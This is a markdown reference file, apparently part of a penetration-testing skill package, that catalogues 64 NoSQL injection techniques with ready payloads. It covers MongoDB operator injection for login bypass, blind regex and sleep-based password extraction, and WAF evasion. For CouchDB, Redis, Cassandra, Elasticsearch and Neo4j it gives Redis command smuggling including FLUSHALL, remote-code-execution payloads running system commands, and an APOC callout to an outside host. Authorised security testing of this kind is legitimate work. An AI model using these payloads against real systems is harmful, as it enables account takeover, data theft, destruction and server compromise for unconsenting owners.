# NoSQLi Technique Catalog (60+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete payload
and when to use it. Grouped §A–§H. Foundation is PortSwigger; advanced entries draw on
PayloadsAllTheThings, OWASP WSTG, MongoDB docs, Invicti/Varonis research, and CVE writeups.
MongoDB unless noted. Replace destructive/DoS actions with read-only PoCs in client work.
Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 8 · §B 12 · §C 8 · §D 10 · §E 6 · §F 6 · §G 6 · §H 8 = **64**
> distinct techniques. Pick by context (`02`), engine, and channel (`01`).

---

## §A — Detection & confirmation primitives

**▸ A1. Bracket-operator coercion probe ★.** The single highest-signal test: does the stack
build a nested object from `param[$op]=x`?
```
username[$ne]=invalid        (changed result vs username=invalid → operator injection)
```

**▸ A2. JSON operator-object probe ★.** Replace a string value with an operator object.
```json
{"username":{"$ne":"invalid"},"password":"x"}      (behaviour change → operator injection)
```

**▸ A3. Syntax metacharacter fuzz.** For string-context sinks; watch for errors/changed page.
```
'      "      `      \      ;      {      }      $Foo      $where
```

**▸ A4. Quote-break / repair pair.** Confirm a `$where`/concatenated-JS string context.
```
'                     (breaks the JS string → error/different page)
this.category == '\''  (escaped quote "repairs" it → confirms string context)
```

**▸ A5. Boolean condition pair (syntax) ★.** TRUE vs FALSE must diverge.
```
' && 0 && 'x          (FALSE)        ' && 1 && 'x          (TRUE)
```

**▸ A6. Always-true override.** Force any condition true (auth/filter bypass confirm).
```
'||'1'=='1
```

**▸ A7. Null-byte truncation.** Chop trailing query conditions after your injection.
```
fizzy'%00             admin'%00
```

**▸ A8. `$where` JS-evaluation toggle ★.** Prove server-side JavaScript runs.
```json
{"username":"wiener","password":"peter","$where":"0"}   (no match)
{"username":"wiener","password":"peter","$where":"1"}   (match → JS is live)
```

---

## §B — Operator injection (the NoSQL-native class)

**▸ B1. `$ne` null — auth bypass ★.** "Not equal to null" ⇒ matches any user/pass.
```json
{"username":{"$ne":null},"password":{"$ne":null}}
```
```
username[$ne]=invalid&password[$ne]=invalid
```

**▸ B2. `$gt`/`$gte`/`$lt` empty-bound bypass ★.** Comparison that every string satisfies.
```json
{"username":{"$gt":""},"password":{"$gt":""}}
{"username":{"$gt":undefined},"password":{"$gt":undefined}}
```

**▸ B3. `$ne` known-wrong value.** When `null` is filtered — compare against a value you
know isn't the real one.
```json
{"username":{"$ne":"foo"},"password":{"$ne":"bar"}}
```

**▸ B4. `$regex` match-all.** Operator where any non-empty / anything matches.
```json
{"username":{"$regex":".*"},"password":{"$regex":".*"}}
{"username":"admin","password":{"$regex":"^.*"}}
```

**▸ B5. `$in` username guessing ★.** Steer the match to a privileged account.
```json
{"username":{"$in":["admin","administrator","root","superadmin"]},"password":{"$gt":""}}
```

**▸ B6. `$nin` exclusion bypass.** "Not in" a tiny set ⇒ matches almost everything.
```
login[$nin][]=admin&login[$nin][]=guest&pass[$ne]=x
```

**▸ B7. `$exists` presence filter.** Return docs that have (or lack) a field — widens
listings, finds hidden/privileged records.
```
user[$exists]=true          price[$exists]=false
```

**▸ B8. `$gt:0` numeric widening.** Turn `find({price:‹input›})` into "all positive".
```json
{"price":{"$gt":0}}
```

**▸ B9. `$or` injected clause.** Inject a disjunction that's always true (when the body is
splatted).
```json
{"$or":[{"username":"admin"},{"1":"1"}]}
{"username":"x","password":"y","$or":[{},{"a":"a"}]}
```

**▸ B10. `$and`/`$nor` logic injection.** Alternate connectives when `$or` is filtered;
`$nor` of false clauses = true.
```json
{"$nor":[{"username":{"$exists":false}}]}
```

**▸ B11. `$expr` aggregation-expression injection.** Compare fields / run aggregation
expressions inside a query (also a filter-bypass path where `$where` is blocked).
```json
{"$expr":{"$eq":[1,1]}}
{"$expr":{"$gt":["$balance",0]}}
```

**▸ B12. Nested / sub-document operator.** Place the operator on a nested path when the
flat field is filtered.
```json
{"profile.role":{"$ne":"user"}}      {"user":{"name":{"$ne":null}}}
```

---

## §C — Syntax injection into server-side JavaScript (`$where`)

For string-context sinks where input is concatenated into a `$where`/JS string.

**▸ C1. JS string breakout + OR-true ★.** Close the quote, add an always-true tail.
```
admin' || '1'=='1
' || 'a'=='a
```

**▸ C2. Boolean AND probe.** Confirm/condition on app data.
```
admin' && this.role=='admin' || 'a'=='b
```

**▸ C3. Character-at-index comparison ★.** Read one char of a field (boolean oracle).
```
admin' && this.password[0]=='a' || 'a'=='b
```

**▸ C4. `.match()` class test.** Does the field contain a digit / pattern?
```
admin' && this.password.match(/\d/) || 'a'=='b
```

**▸ C5. Field-existence probe.** Does a field exist on the document?
```
admin' && this.password!='                 admin' && this.foo!='
```

**▸ C6. `Object.keys(this)` field enumeration ★.** Leak field *names* char-by-char.
```json
{"$where":"Object.keys(this)[0].match('^.{0}a.*')"}
```

**▸ C7. Null-byte comment-out.** Drop the rest of the concatenated JS/query.
```
admin'%00
```

**▸ C8. Top-level `$where` string injection.** When the body is splatted into `find()`,
inject the whole JS predicate.
```json
{"$where":"this.username=='admin' && this.isAdmin==true"}
{"$where":"return true"}
```

---

## §D — Blind extraction (boolean & timing)

**▸ D1. `$regex` prefix walk ★.** Confirm each leading char of a protected field.
```json
{"username":"admin","password":{"$regex":"^a"}}      (TRUE if starts with 'a')
{"username":"admin","password":{"$regex":"^ad"}}     (extend the prefix)
```

**▸ D2. `$regex` urlencoded prefix walk.** Same oracle via bracket notation.
```
username[$ne]=x&password[$regex]=^a
username[$ne]=x&password[$regex]=md.*
```

**▸ D3. `$regex` length discovery.** `.{n}` pins the exact length before char-walking.
```
password[$regex]=^.{8}$           (TRUE ⇒ length is 8)
password[$regex]=.{3}             (contains ≥3 chars)
```

**▸ D4. `$regex` anchored exact-match confirm.** Verify a fully-recovered value.
```json
{"username":"admin","password":{"$regex":"^mdp$"}}
```

**▸ D5. `$where` char-compare boolean ★.** Blind extraction via JS when `$regex` is filtered.
```
admin' && this.password[0]=='a' || 'a'=='b
```

**▸ D6. `$where` `sleep()` baseline timing ★.** Establish the delay primitive.
```json
{"$where":"sleep(5000)"}
```

**▸ D7. `$where` conditional timing (char) ★.** Delay only when the guessed char matches.
```
admin'+function(x){if(x.password[0]==='a'){sleep(5000)};}(this)+'
```

**▸ D8. `$where` busy-loop timing (no `sleep`).** When `sleep` is unavailable — spin until a
deadline, conditioned on data.
```
admin'+function(x){var t=new Date(new Date().getTime()+5000);while((x.password[0]==='a')&&t>new Date()){};}(this)+'
```

**▸ D9. Binary-search char extraction.** Compare with `>`/`<` (or charCodeAt) to cut
requests/char from ~95 to ~7.
```
admin' && this.password.charCodeAt(0)>77 || 'a'=='b
```

**▸ D10. Boolean via result presence.** No content diff? Use "doc returned vs not" (a 302
redirect, an item appearing, a count change) as the oracle for any D1–D9 condition.
```json
{"username":{"$eq":"admin"},"password":{"$regex":"^a"}}   // 302 to /dashboard = TRUE
```

---

## §E — Enumeration (fields, collections, types, lengths)

**▸ E1. Field-name extraction via `Object.keys` ★.** Walk every key of the current doc.
```json
{"$where":"Object.keys(this)[1].match('^.{0}p.*')"}     // 2nd field starts with 'p'
```

**▸ E2. Field count.** How many fields does the document have?
```
' && Object.keys(this).length==5 || 'a'=='b
```

**▸ E3. Value length via `$regex`.** Exact length of a known field (D3 applied per field).
```
secret[$regex]=^.{16}$
```

**▸ E4. Type probing with `$type`.** Identify a field's BSON type (steer later operators).
```json
{"token":{"$type":"string"}}        {"flags":{"$type":"array"}}
```

**▸ E5. Collection/data-shape via `$where` globals.** In vulnerable JS contexts, inspect
document/engine state (field values, nested arrays) to map the schema.
```
' && this.constructor.name=='Object' || 'a'=='b
```

**▸ E6. Mongoose/populate relation leak.** Operator-inject a populated/ref field to pull
related documents (`user[$ne]=null` on a ref filter returns joined data the UI hides).
```json
{"owner":{"$ne":null}}
```

---

## §F — Server-side JavaScript execution & advanced MongoDB

**▸ F1. `$where` arbitrary JS ★.** Any expression runs in the mongod JS engine (if enabled).
```json
{"$where":"return (this.a==1)"}        {"$where":"1==1"}
```

**▸ F2. `$function` aggregation JS (MongoDB ≥4.4) ★.** Run JS in an aggregation stage.
```json
{"$expr":{"$function":{"body":"function(){return true}","args":[],"lang":"js"}}}
```

**▸ F3. `$accumulator` aggregation JS.** JS in a `$group` accumulator — alternate JS sink.
```json
{"$group":{"_id":null,"x":{"$accumulator":{"init":"function(){return 0}","accumulate":"function(s){return s}","accumulateArgs":[],"merge":"function(a,b){return a}","lang":"js"}}}}
```

**▸ F4. `mapReduce` JS.** Legacy map/reduce functions execute JS server-side.
```js
db.col.mapReduce("function(){emit(1,1)}","function(k,v){return v}",{out:"o"})
```

**▸ F5. Legacy `db.eval()` / `group()` RCE.** Old MongoDB (<4.2 `eval`) ran arbitrary JS
server-side — direct code exec where reachable.
```js
db.eval("function(){return 1}")
```

**▸ F6. Aggregation `$lookup` cross-collection exfil ★.** Join a sensitive collection into
a readable result when you can influence a pipeline.
```json
[{"$lookup":{"from":"users","localField":"x","foreignField":"x","as":"u"}},{"$unwind":"$u"},{"$project":{"u.password":1}}]
```

---

## §G — WAF / filter / sanitizer bypass (catalog; full detail in `06`)

**▸ G1. JSON ↔ urlencoded switch ★.** Send the operator in whichever body format the WAF
*doesn't* inspect (form endpoint that also accepts JSON, or vice-versa).
```json
{"username":{"$ne":null}}         vs         username[$ne]=
```

**▸ G2. Content-type coercion.** Flip `Content-Type` to `application/json` / `text/plain`
so a JSON-blind WAF or a type-casting layer mis-handles the body (`06`).

**▸ G3. `$`/operator URL-encoding.** Dodge key filters that match literal `$`/`[`.
```
username%5B%24ne%5D=            (username[$ne]=)
```

**▸ G4. Duplicate-key last-wins ★.** MongoDB keeps the last key of a duplicated JSON field;
put benign first, payload last.
```json
{"username":"admin","username":{"$ne":null}}
```

**▸ G5. Nested / dotted-path operator.** When top-level `$`-keys are stripped, hide the
operator under a nested field (`a.$ne` / sub-doc) the sanitizer misses (`06`, §B12).

**▸ G6. Unicode / alternate encoding of JS keywords.** In `$where`/Cypher contexts, build
identifiers from `\uXXXX` / `String.fromCharCode` so regex filters don't see the keyword.
```
this['pass'+'word']           this[String.fromCharCode(112,119)]
```

---

## §H — Other engines

**▸ H1. CouchDB Mango selector injection ★.** User input reaching a `_find` selector object
accepts the same operators.
```json
POST /db/_find  {"selector":{"password":{"$gt":null}},"limit":100}
{"selector":{"$or":[{"user":"admin"},{"_id":{"$gt":null}}]}}
```

**▸ H2. CouchDB `_all_docs` / view enumeration.** Dump document IDs/contents when the HTTP
API or a view is reachable (default-install / auth gap).
```
GET /db/_all_docs?include_docs=true
```

**▸ H3. Redis CRLF command injection ★.** Smuggle extra commands via `\r\n` into a value
concatenated into the RESP protocol.
```
key\r\nCONFIG SET dir /var/www/html\r\n
foo%0d%0aFLUSHALL%0d%0a
```

**▸ H4. Redis Lua `EVAL` injection.** Input reaching `EVAL`/`SCRIPT LOAD` runs Lua; recurrent
engine-RCE CVEs (e.g. CVE-2025-49844 RediShell).
```
EVAL "return redis.call('GET',KEYS[1])" 1 secret
```

**▸ H5. Cassandra CQL comment auth bypass.** No stacked queries / `UNION` / `SLEEP`; comment
out the password check.
```sql
admin'--       ' OR 1=1 ALLOW FILTERING--
```

**▸ H6. Cassandra UDF RCE.** User-defined functions execute arbitrary code (CVE-2021-44521)
where `CREATE FUNCTION` is reachable.
```sql
CREATE FUNCTION x(i int) RETURNS NULL ON NULL INPUT RETURNS int LANGUAGE java AS 'Runtime.getRuntime().exec("id"); return i;';
```

**▸ H7. Elasticsearch script injection (MVEL/Groovy/Painless) ★.** Input reaching a `script`
field runs in the scripting engine — RCE lineage (CVE-2014-3120 MVEL, CVE-2015-1427 Groovy).
```json
{"query":{"match_all":{}},"sort":{"_script":{"type":"number","script":{"lang":"painless","source":"Runtime.getRuntime().exec('id');0"}}}}
```

**▸ H8. Neo4j Cypher + APOC injection ★.** Break into concatenated Cypher; escalate via APOC
procedures that execute strings or call out (exfil/SSRF/RCE).
```cypher
' RETURN 1 AS x UNION CALL dbms.components() YIELD name RETURN name AS x//
' CALL apoc.load.jsonParams('http://‹ID›.oast.site',{},null) YIELD value RETURN 1//
```

---

## Choosing fast

- Coercion works (`param[$ne]=x` / `{"$ne":null}` changes behaviour)? → §B, then `05`.
- Only a string context / `$where` present? → §C and §F.
- No data shown, response differs on a condition? → §D (`$regex`/`$where` boolean).
- Totally silent, response can hang? → §D timing (`$where sleep`/busy-loop).
- Need field/collection names? → §C6/§E.
- A key/char is filtered? → §G and `06-waf-and-filter-bypass.md`.
- Engine isn't MongoDB? → §H, `04`, and `08`.
- Confirmed and want the whole DB? → automate with NoSQLMap/nosqli (`09`).
